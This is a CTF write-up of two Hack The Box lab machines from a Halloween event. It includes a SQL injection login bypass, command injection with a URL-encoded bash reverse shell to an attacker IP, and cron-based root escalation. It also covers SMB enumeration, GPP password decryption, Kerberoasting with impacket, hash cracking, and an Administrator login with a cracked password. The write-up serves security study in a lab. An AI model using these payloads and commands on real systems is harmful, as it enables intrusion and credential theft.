# Welcome to the Hack-Or-Threat2023 wiki!
This Halloween event on HTB consisted of a listing of retired machines picked at random based on account completion of anyone who had signed up for the event hadn't completed, with a time limit & point based system. Alongside some custom machines they'd made also, here are the two machines I had time for notes:
## LINUX MACHINE 
1. This box has a default apache page on port 80, port 22 open and port 53 with "domain" service - this is strange and normally is a DNS server that hasnt been configured properly so we need to perform a reverse dns lookup
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/08729af9-03c5-4271-b8ef-cba69af4835b)
2. From this we find the address cronos.htb - we can dig this address to get more info on it: 
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/d152bd4e-e01c-48a9-9efd-3dca7258f1b5)
3. The following values can now be added to the host file:
>cronos.htb
>admin.cronos.htb
>ns1.cronos.htb
>www.cronos.htb
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/32ae148e-5579-43b6-b658-27eb7ff24715)
4. Targeting these parameters with basic SQL injection methods and nothing seemed to work. I went to the ol’ reliable github repo called PayloadAllTheThings, picked a random SQL authentication bypass payload, added them to both username and password fields and got in.
' or 1=1-- - works
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/436d0e81-062b-43aa-9230-ac2c1e6f1ad1)
5. Once in here there is ping functionality on the website but if you see how this is passed through via burp you can set the command to any you like:
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/b0cf8e3d-40e5-4f99-9c25-4d4df7bb8740)
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/39e795e7-b5df-4aff-a743-485c2a21373d)
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/cc751ddf-7553-4255-91b7-cb544b64f3e6)
6. All I have to do is use URL ENCODER to encode a rev shell and put my IP and port in it - Put this in the command varialbe or both in the right order for rev-shell. Tried nc didnt work so used bash. 
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/b99bfac9-8a1a-4eb0-a15d-e37b9629c116)
Command after encoder: command=bash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F10.10.14.3%2F80%200%3E%261%27&host=
7. Linpeas highlighted a couple of cronjobs running on the machine
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/cd5f13c7-5381-4b74-8742-ec6ca05bfd60)
8. A PHP file calledd "Artisan" is being run as root, this is good because if we add a shell line into the file and restart the cronjob task we will get a root shell:
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/500b14ad-3dda-41ec-b8f5-a56102426e1b)

## WINDOWS MACHINE 
1. Port Scan:
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/3c58b1b0-ae9d-4cd4-89da-38d6b12bf490)
2. Anonymous SMB always Interesting.  Enum the anonymous SMB Port for directories
>smbclient -L //10.10.10.100
>smbclient -N //10.10.10.100/Replication
>RECURSE ON
>PROMPT OFF
>mget *
3. Read only dir open, within this was 1 file called groups.xml 
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/c4033c77-8574-417a-aa7d-43ece7068e26)
4.There was a file called groups.xml which contained some sort of hashed password and the name of the user group 
5. We can use group-olicy-preference decryt tool (gpp-decrypt) to extract the C Password from the groups.xml file, giving us credentials combined with "Active.htb" user/domain
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/65686a25-b146-4e91-8755-3c6520879703)
6. As we know this is Active Directory and we now have group policy credentials, we can run ldapsearch to look into the ldap port 389 which is linked to 445 which is a longer manual way of doing it or use impacket python scripts to enumerate user data from the group - GetADUsers.py & GetUsersSPNs.py 
 >python GetADUsers.py -all active.htb/svc_tgs -dc-ip 10.10.10.100
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/61952fa3-07d6-4206-8c80-773d03b67b11)
7. The next stage is to extract the hashes using "GetUsersSPNs.py"
>python GetUserSPNs.py active.htb/svc_tgs -dc-ip 10.10.10.100 
>python GetUserSPNs.py active.htb/svc_tgs -dc-ip 10.10.10.100 -request 
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/16991e14-92cc-4f2c-8da2-9ac0e663f3b8)
8. Save this as to open with subl > hash.txt "Subl hash.txt"
9. The next stage is to use hashcat with the rockyou.txt wordlist to unhash the hash
>hashcat -m 13100 hash.txt /usr/share/wordlists/rockyou.txt --force --potfile-disable
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/48fd5ca4-def9-4925-9446-a5d4316708e4)
10.  To ensure the hash is correct we can also use john to crack it:
> john --format:krb5tgs hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/c3807a36-bdd8-4c8a-ab57-0c1dcebafb40)
11. The final stage is to copy wmiexec.py from the impacket folder and run it with the creds to login to the device:
> cp ~/Documents/impacket/examples/wmiexec.py .
> wmiexec.py active.htb/Administrator:Ticketmaster1968@10.10.10.100
![image](https://github.com/DOV3Y/Hack-Or-Threat2023/assets/89396131/3043ae49-e97e-41b6-8586-ae130c6cedb1)



